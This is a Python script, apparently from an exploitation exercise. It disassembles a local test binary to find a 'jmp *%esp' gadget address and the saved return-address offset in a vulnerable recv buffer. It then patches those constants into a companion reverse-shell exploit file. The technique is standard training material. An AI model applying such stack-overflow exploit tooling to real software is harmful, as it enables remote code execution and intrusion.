#!/usr/bin/env python3
"""
sync_offsets.py — sincroniza las constantes del exploit con el binario
recien compilado. No announce nada al cliente: lee el PROPIO binario.

  1. Direccion del trampolin waifu_jmp_esp (jmp *%esp) via `nm`.
     Fija: el binario es estatico y sin PIE (mismo en cualquier maquina
     y despues de cualquier reinicio).
  2. Offset del saved EIP dentro de leer_grande() via objdump:
     offset = (distancia del buffer a ebp) + 4.

Ambos valores se reescriben como DEFAULT_RET / DEFAULT_GADGET en
exploit_reverse_waifu.py (una sola fuente de verdad, sin intervencion
manual y sin que el cliente vea nada).
"""
import re
import subprocess
import sys
import os

HERE = os.path.dirname(os.path.abspath(__file__))
BIN = os.path.join(HERE, 'waifu_bot')
EXPLOIT = os.path.join(HERE, 'exploit_reverse_waifu.py')


def direccion_trampolin() -> int:
    """Direccion de la instruccion `jmp *%esp` (ff e4) DENTRO de
    waifu_jmp_esp. Ojo: gcc -O0 emite prologo (push ebp; mov esp,ebp) que
    CORROMPERIA esp antes del jmp -> hay que apuntar a la instruccion, no
    a la entrada de la funcion."""
    out = subprocess.run(['nm', BIN], capture_output=True, text=True,
                         check=True).stdout
    sym = None
    for line in out.splitlines():
        parts = line.split()
        # C++ mangle: _ZL13waifu_jmp_espv  (estatico: 't' = texto local)
        if len(parts) == 3 and 'waifu_jmp_esp' in parts[2]:
            sym = int(parts[0], 16)
            break
    if sym is None:
        raise RuntimeError('waifu_jmp_esp no esta en la symtab (¿fue descartada?)')

    dis = subprocess.run(['objdump', '-d', '-M', 'att', BIN],
                         capture_output=True, text=True, check=True).stdout
    m = re.search(r'<\S*waifu_jmp_esp\S*>:\n(.*?)(?=\n[0-9a-f]+ <|\Z)',
                  dis, re.S)
    if not m:
        raise RuntimeError('waifu_jmp_esp sin desensamblado')
    for line in m.group(1).splitlines():
        mm = re.match(r'\s*([0-9a-f]+):\s+ff e4\s+jmp\s+\*%esp', line)
        if mm:
            return int(mm.group(1), 16)
    raise RuntimeError('no se encontro "jmp *%esp" dentro de waifu_jmp_esp')


def offset_ret() -> int:
    dis = subprocess.run(['objdump', '-d', '-M', 'att', BIN],
                         capture_output=True, text=True, check=True).stdout
    # aislar el bloque de leer_grande (nombre mangleado por C++)
    m = re.search(r'<\S*leer_grande\S*>:\n(.*?)(?=\n[0-9a-f]+ <|\Z)', dis, re.S)
    if not m:
        raise RuntimeError('leer_grande no encontrada en el desensamblado')
    bloque = m.group(1)
    # el buffer se pasa a recv como 2º arg: buscar el ultimo
    # "lea -0xN(%ebp),%reg" antes del call a recv
    lineas = bloque.splitlines()
    idx_recv = next(i for i, l in enumerate(lineas) if 'recv' in l)
    buffer_off = None
    for l in reversed(lineas[:idx_recv]):
        mm = re.search(r'lea\s+-0x([0-9a-f]+)\(%ebp\),%e\w+', l)
        if mm:
            buffer_off = int(mm.group(1), 16)
            break
    if buffer_off is None:
        # plan B: el lea mas negativo del frame (el buffer es el local grande)
        offs = [int(x, 16) for x in
                re.findall(r'lea\s+-0x([0-9a-f]+)\(%ebp\)', bloque)]
        if not offs:
            raise RuntimeError('no se encontro el buffer en leer_grande')
        buffer_off = max(offs)
    return buffer_off + 4          # saved EIP = ebp+4 ; buffer = ebp-buffer_off


def parchear_exploit(ret: int, gadget: int) -> None:
    src = open(EXPLOIT, encoding='utf-8').read()
    src, n1 = re.subn(r'DEFAULT_RET\s*=\s*\d+', f'DEFAULT_RET = {ret}', src)
    src, n2 = re.subn(r'DEFAULT_GADGET\s*=\s*0x[0-9a-fA-F]+',
                      f'DEFAULT_GADGET = 0x{gadget:08x}', src)
    if n1 != 1 or n2 != 1:
        raise RuntimeError(f'no se pudo parchear el exploit (ret:{n1} gad:{n2})')
    open(EXPLOIT, 'w', encoding='utf-8').write(src)


def main() -> int:
    ret = offset_ret()
    gadget = direccion_trampolin()
    parchear_exploit(ret, gadget)
    print(f'[sync] leer_grande: offset del return = {ret}')
    print(f'[sync] trampolin waifu_jmp_esp = 0x{gadget:08x}')
    print(f'[sync] exploit actualizado (DEFAULT_RET/DEFAULT_GADGET)')
    return 0


if __name__ == '__main__':
    sys.exit(main())